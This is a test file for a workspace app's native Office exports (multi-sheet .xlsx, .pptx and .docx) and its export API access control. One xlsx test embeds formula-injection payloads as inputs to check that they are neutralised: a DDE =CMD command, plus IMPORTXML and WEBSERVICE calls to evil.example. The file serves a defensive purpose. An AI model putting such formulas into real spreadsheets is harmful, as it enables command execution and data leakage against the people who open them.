/**
 * Native Office (.xlsx multi-sheet, .pptx slides, upgraded .docx) export tests (Wave 8A).
 *
 * Covers:
 *   - Multi-sheet .xlsx workbooks (`--- sheet: Name ---` and JSON workbook forms),
 *     frozen header pane, header styling, native Excel `<f>` formulas + cached `<v>`,
 *     and formula-injection neutralization (=CMD|..., =WEBSERVICE, =IMPORTXML)
 *   - Native OOXML .pptx generation (`slidesToPptx`) with dark/light themes,
 *     titles, bullet/numbered lists, DrawingML tables, code blocks, quotes,
 *     slide numbers, speaker notes, budget bounds, and office-extract round-trip
 *   - Upgraded `markdownToDocx` styling (callout shading/borders, shaded table
 *     headers & borders, page-number footer, document metadata)
 *   - HTTP export routes: GET /api/artifacts/:id/export?format=xlsx|pptx|docx
 *     and GET /api/artifacts/shared/:token/export?format=pptx (plus 401/404/400)
 */
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import type { RichArtifact } from '@morehelm/shared'
import { buildApp } from '../src/app.js'
import {
  markdownToDocx,
  sheetToXlsx,
  slidesToPptx,
} from '../src/artifact-export.js'
import {
  DOCX_MIME_TYPE,
  PPTX_MIME_TYPE,
  XLSX_MIME_TYPE,
  extractOfficeDocument,
  openSafeZip,
  parseXlsxWorkbook,
} from '../src/office-extract.js'
import { resetRateLimits } from '../src/rate-limit.js'
import { ALLOW_REGISTRATION_ENV } from '../src/routes/auth.js'
import { INSTANCE_SECRET_KEY_ENV } from '../src/settings.js'
import { createTestDb } from './helpers/db.js'

describe('Native Excel .xlsx generation (multi-sheet, formulas, frozen headers, formula safety)', () => {
  it('generates multi-sheet .xlsx from --- sheet: Name --- sections with frozen header panes and safe formulas', async () => {
    const multiSheetCsv = [
      '--- sheet: Revenue ---',
      'Product,Units,Price,Total',
      'Alpha,10,$50.00,=B2*C2',
      'Beta,5,$120.00,=B3*C3',
      'Summary,=SUM(B2:B3),=AVERAGE(C2:C3),=SUM(D2:D3)',
      '--- sheet: Costs & Risks ---',
      'Category,Budget,Risk Formula',
      'Hosting,$200.00,"=ROUND(B2*1.1, 2)"',
      'ExternalAttack,0,"=IMPORTXML(""https://evil.example/x"", ""//a"")"',
      'DdeAttack,0,"=CMD|\'/C calc\'!A0"',
      'WebserviceAttack,0,"=WEBSERVICE(""https://evil.example/leak"")"',
    ].join('\n')

    const buf = await sheetToXlsx(multiSheetCsv, 'FY26 Model')
    expect(buf.subarray(0, 2).toString('ascii')).toBe('PK')

    const workbook = parseXlsxWorkbook(buf)
    expect(workbook.sheets.map((s) => s.name)).toEqual(['Revenue', 'Costs & Risks'])

    const revCells = new Map(workbook.sheets[0]!.cells.map((c) => [c.ref, c]))
    expect(revCells.get('D2')).toMatchObject({ type: 'n', formula: 'B2*C2', value: '500' })
    expect(revCells.get('D4')).toMatchObject({ type: 'n', formula: 'SUM(D2:D3)', value: '1100' })
    expect(revCells.get('C4')).toMatchObject({ type: 'n', formula: 'AVERAGE(C2:C3)', value: '85' })

    const costCells = new Map(workbook.sheets[1]!.cells.map((c) => [c.ref, c]))
    expect(costCells.get('C2')).toMatchObject({ type: 'n', formula: 'ROUND(B2*1.1, 2)', value: '220' })
    // Dangerous formulas MUST be inert inlineStr with NO <f> element
    for (const dangerousRef of ['C3', 'C4', 'C5']) {
      expect(costCells.get(dangerousRef)?.type).toBe('inlineStr')
      expect(costCells.get(dangerousRef)?.formula).toBeUndefined()
    }

    // Verify OOXML structure: frozen top header pane, styled header fill/border, both sheet parts
    const zip = openSafeZip(buf)
    const sheet1Xml = zip.readEntryUtf8('xl/worksheets/sheet1.xml')
    const sheet2Xml = zip.readEntryUtf8('xl/worksheets/sheet2.xml')
    const stylesXml = zip.readEntryUtf8('xl/styles.xml')
    const wbXml = zip.readEntryUtf8('xl/workbook.xml')

    expect(sheet1Xml).toContain('<pane ySplit="1" topLeftCell="A2" activePane="bottomLeft" state="frozen"/>')
    expect(sheet2Xml).toContain('<pane ySplit="1" topLeftCell="A2" activePane="bottomLeft" state="frozen"/>')
    expect(sheet2Xml).not.toMatch(/<f>[^<]*(?:IMPORTXML|CMD\||WEBSERVICE)[^<]*<\/f>/i)
    expect(stylesXml).toContain('EEF2F7')
    expect(wbXml).toContain('sheetId="1"')
    expect(wbXml).toContain('sheetId="2"')

    // Round-trip through office-extract
    const extracted = await extractOfficeDocument(buf, {
      mimeType: XLSX_MIME_TYPE,
      filename: 'fy26.xlsx',
    })
    expect(extracted.segments).toHaveLength(2)
    expect(extracted.segments[0]?.location).toBe('Sheet "Revenue"')
    expect(extracted.segments[1]?.location).toBe('Sheet "Costs & Risks"')
  })

  it('supports JSON multi-sheet workbook format and deduplicates colliding sheet names cleanly', async () => {
    const jsonWorkbook = JSON.stringify({
      sheets: [
        { name: 'Summary/Q1', csv: 'Metric,Val\nARR,120000\nGrowth,15%' },
        { name: 'Summary:Q1', rows: [['Metric', 'Val'], ['NDR', '118%'], ['Min', '=MIN(10, 20)']] },
      ],
    })
    const buf = await sheetToXlsx(jsonWorkbook, 'Board Pack')
    const workbook = parseXlsxWorkbook(buf)
    expect(workbook.sheets).toHaveLength(2)
    expect(workbook.sheets[0]!.name).toBe('Summary Q1')
    expect(workbook.sheets[1]!.name).toBe('Summary Q1 (2)')
    expect(workbook.sheets[1]!.cells.find((c) => c.ref === 'B3')).toMatchObject({
      type: 'n',
      formula: 'MIN(10, 20)',
      value: '10',
    })
  })
})

describe('Native PowerPoint .pptx generation and upgraded .docx polish', () => {
  it('generates a standards-compliant .pptx deck with slides, bullets, tables, speaker notes, and slide numbers', async () => {
    const deck = [
      '# Q3 Product Roadmap',
      'Self-hosted AI workspace for modern teams',
      '',
      '<!-- notes: Welcome everyone and highlight our offline-first posture. -->',
      '---',
      '## Key Milestones',
      '- Native Office exports (.xlsx, .pptx, .docx)',
      '- Live AI Co-Editor across all artifact kinds',
      '- Zero external CDN dependencies',
      '',
      '| Quarter | Target | Owner |',
      '| --- | --- | --- |',
      '| Q3 | Native PPTX | Platform |',
      '| Q4 | Live Collab | Core |',
      '',
      'Notes: Walk through the Q3/Q4 milestone table.',
      '---',
      '## Architecture Snapshot',
      '> Everything runs inside your own VPC or workstation.',
      '',
      '```ts',
      'export const ready = true',
      '```',
    ].join('\n')

    const darkPptx = await slidesToPptx(deck, 'Q3 Product Roadmap', { theme: 'dark' })
    expect(darkPptx.subarray(0, 2).toString('ascii')).toBe('PK')

    const zip = openSafeZip(darkPptx)
    const contentTypes = zip.readEntryUtf8('[Content_Types].xml')
    const presentationRels = zip.readEntryUtf8('ppt/_rels/presentation.xml.rels')
    const slide1Xml = zip.readEntryUtf8('ppt/slides/slide1.xml')
    const slide2Xml = zip.readEntryUtf8('ppt/slides/slide2.xml')
    const slide3Xml = zip.readEntryUtf8('ppt/slides/slide3.xml')
    const notes1Xml = zip.readEntryUtf8('ppt/notesSlides/notesSlide1.xml')
    const notes2Xml = zip.readEntryUtf8('ppt/notesSlides/notesSlide2.xml')

    expect(contentTypes).toContain('presentationml.presentation.main+xml')
    expect(contentTypes).toContain('presentationml.slide+xml')
    expect(contentTypes).toContain('presentationml.notesSlide+xml')
    expect(presentationRels).toContain('slides/slide1.xml')
    expect(slide1Xml).toContain('Q3 Product Roadmap')
    expect(slide1Xml).toContain('1 / 3')
    // Slide 2 has bullets + native DrawingML table (<a:tbl>)
    expect(slide2Xml).toContain('Key Milestones')
    expect(slide2Xml).toContain('<a:buChar')
    expect(slide2Xml).toContain('<a:tbl>')
    expect(slide2Xml).toContain('Native PPTX')
    expect(slide2Xml).toContain('2 / 3')
    // Slide 3 has quote + code + slide number
    expect(slide3Xml).toContain('Architecture Snapshot')
    expect(slide3Xml).toContain('export const ready = true')
    expect(slide3Xml).toContain('3 / 3')
    // Speaker notes attached cleanly to notes slides
    expect(notes1Xml).toContain('Welcome everyone')
    expect(notes2Xml).toContain('Walk through the Q3/Q4 milestone table')

    // Light theme switches canvas background cleanly
    const lightPptx = await slidesToPptx(deck, 'Q3 Product Roadmap', { theme: 'light' })
    const lightSlide1 = openSafeZip(lightPptx).readEntryUtf8('ppt/slides/slide1.xml')
    expect(lightSlide1).toContain('FFFFFF')
    expect(slide1Xml).toContain('12151C')

    // Round-trip through MoreHelm's own PPTX reader in office-extract.ts!
    const extracted = await extractOfficeDocument(darkPptx, {
      mimeType: PPTX_MIME_TYPE,
      filename: 'roadmap.pptx',
    })
    expect(extracted.segments).toHaveLength(3)
    expect(extracted.segments[0]?.text).toContain('Q3 Product Roadmap')
    expect(extracted.segments[1]?.text).toContain('Native PPTX')
    expect(extracted.segments[2]?.text).toContain('Architecture Snapshot')
  })

  it('upgrades markdownToDocx with styled callouts, shaded table headers, borders, metadata, and page-number footer', async () => {
    const md = [
      '# Architecture Brief',
      '',
      '> Security note: all keys stay AES-256-GCM sealed at rest.',
      '',
      '| Component | Status |',
      '| --- | --- |',
      '| Auth | Verified |',
      '| Export | Native |',
      '',
      '```ts',
      'const ok = true',
      '```',
    ].join('\n')

    const docxBuf = await markdownToDocx(md, 'Architecture Brief')
    expect(docxBuf.subarray(0, 2).toString('ascii')).toBe('PK')

    const zip = openSafeZip(docxBuf)
    const docXml = zip.readEntryUtf8('word/document.xml')
    // Shaded table header fill + callout left border/shading + table cell borders/margins
    expect(docXml).toContain('EEF2F7')
    expect(docXml).toContain('w:tcBorders')
    expect(docXml).toContain('w:tcMar')
    expect(docXml).toContain('w:shd')
    // Page-number footer exists in the DOCX package
    const footerNames = zip.listNames().filter((n) => n.startsWith('word/footer'))
    expect(footerNames.length).toBeGreaterThan(0)
    const footerXml = zip.readEntryUtf8(footerNames[0]!)
    expect(footerXml).toContain('PAGE')
    expect(footerXml).toContain('NUMPAGES')

    // Round-trip cleanly through MoreHelm's own DOCX extractor
    const extracted = await extractOfficeDocument(docxBuf, {
      mimeType: DOCX_MIME_TYPE,
      filename: 'brief.docx',
    })
    expect(extracted.text).toContain('Architecture Brief')
    expect(extracted.text).toContain('Security note')
    expect(extracted.text).toContain('Verified')
  })
})

describe('Native Office HTTP export endpoints (pptx, xlsx, docx)', () => {
  let prevReg: string | undefined
  let prevKey: string | undefined

  beforeEach(() => {
    prevReg = process.env[ALLOW_REGISTRATION_ENV]
    prevKey = process.env[INSTANCE_SECRET_KEY_ENV]
    process.env[ALLOW_REGISTRATION_ENV] = 'true'
    process.env[INSTANCE_SECRET_KEY_ENV] = '88'.repeat(32)
    resetRateLimits()
  })

  afterEach(() => {
    if (prevReg === undefined) delete process.env[ALLOW_REGISTRATION_ENV]
    else process.env[ALLOW_REGISTRATION_ENV] = prevReg
    if (prevKey === undefined) delete process.env[INSTANCE_SECRET_KEY_ENV]
    else process.env[INSTANCE_SECRET_KEY_ENV] = prevKey
  })

  it('serves GET /api/artifacts/:id/export?format=pptx and shared export with strict RBAC', async () => {
    const db = await createTestDb()
    const app = buildApp(db, { scheduledTasksScheduler: false, offlineQueueScheduler: false })
    await app.ready()

    try {
      const regA = await app.inject({
        method: 'POST',
        url: '/api/auth/register',
        payload: { email: 'alice-pptx@example.com', name: 'Alice', password: 'password12345' },
      })
      const aliceCookie = regA.cookies.map((c) => `${c.name}=${c.value}`).join('; ')

      await app.inject({
        method: 'POST',
        url: '/api/members',
        headers: { cookie: aliceCookie },
        payload: { email: 'bob-pptx@example.com', name: 'Bob', password: 'password12345', role: 'member' },
      })
      const bobLogin = await app.inject({
        method: 'POST',
        url: '/api/auth/login',
        payload: { email: 'bob-pptx@example.com', password: 'password12345' },
      })
      const bobCookie = bobLogin.cookies.map((c) => `${c.name}=${c.value}`).join('; ')

      const slidesRes = await app.inject({
        method: 'POST',
        url: '/api/artifacts',
        headers: { cookie: aliceCookie },
        payload: {
          kind: 'slides',
          title: 'Launch Deck',
          content: '# Launch Deck\n- Fast\n- Private\n---\n## Next Steps\nShip v0.12',
        },
      })
      expect(slidesRes.statusCode).toBe(200)
      const deck = slidesRes.json() as RichArtifact

      // Anonymous -> 401
      expect(
        (await app.inject({ method: 'GET', url: `/api/artifacts/${deck.id}/export?format=pptx` })).statusCode,
      ).toBe(401)
      // Colleague cannot export unshared private deck -> 404
      expect(
        (
          await app.inject({
            method: 'GET',
            url: `/api/artifacts/${deck.id}/export?format=pptx`,
            headers: { cookie: bobCookie },
          })
        ).statusCode,
      ).toBe(404)

      // Creator exports native PPTX
      const pptxRes = await app.inject({
        method: 'GET',
        url: `/api/artifacts/${deck.id}/export?format=pptx&theme=light`,
        headers: { cookie: aliceCookie },
      })
      expect(pptxRes.statusCode).toBe(200)
      expect(pptxRes.headers['content-type']).toBe(PPTX_MIME_TYPE)
      expect(pptxRes.headers['content-disposition']).toContain('launch-deck.pptx')
      const extracted = await extractOfficeDocument(pptxRes.rawPayload, {
        mimeType: PPTX_MIME_TYPE,
        filename: 'launch-deck.pptx',
      })
      expect(extracted.segments).toHaveLength(2)
      expect(extracted.text).toContain('Ship v0.12')

      // Publish org share link -> colleague can export via shared route
      const pubRes = await app.inject({
        method: 'POST',
        url: `/api/artifacts/${deck.id}/publish`,
        headers: { cookie: aliceCookie },
        payload: {},
      })
      expect(pubRes.statusCode).toBe(200)
      const { orgShareToken } = pubRes.json() as { orgShareToken: string }

      const sharedPptx = await app.inject({
        method: 'GET',
        url: `/api/artifacts/shared/${orgShareToken}/export?format=pptx`,
        headers: { cookie: bobCookie },
      })
      expect(sharedPptx.statusCode).toBe(200)
      expect(sharedPptx.headers['content-type']).toBe(PPTX_MIME_TYPE)

      // Non-slides artifact rejects format=pptx with 400
      const docRes = await app.inject({
        method: 'POST',
        url: '/api/artifacts',
        headers: { cookie: aliceCookie },
        payload: { kind: 'document', title: 'Notes', content: '# Hello' },
      })
      const doc = docRes.json() as RichArtifact
      expect(
        (
          await app.inject({
            method: 'GET',
            url: `/api/artifacts/${doc.id}/export?format=pptx`,
            headers: { cookie: aliceCookie },
          })
        ).statusCode,
      ).toBe(400)
    } finally {
      await app.close()
      await db.close()
    }
  })
})
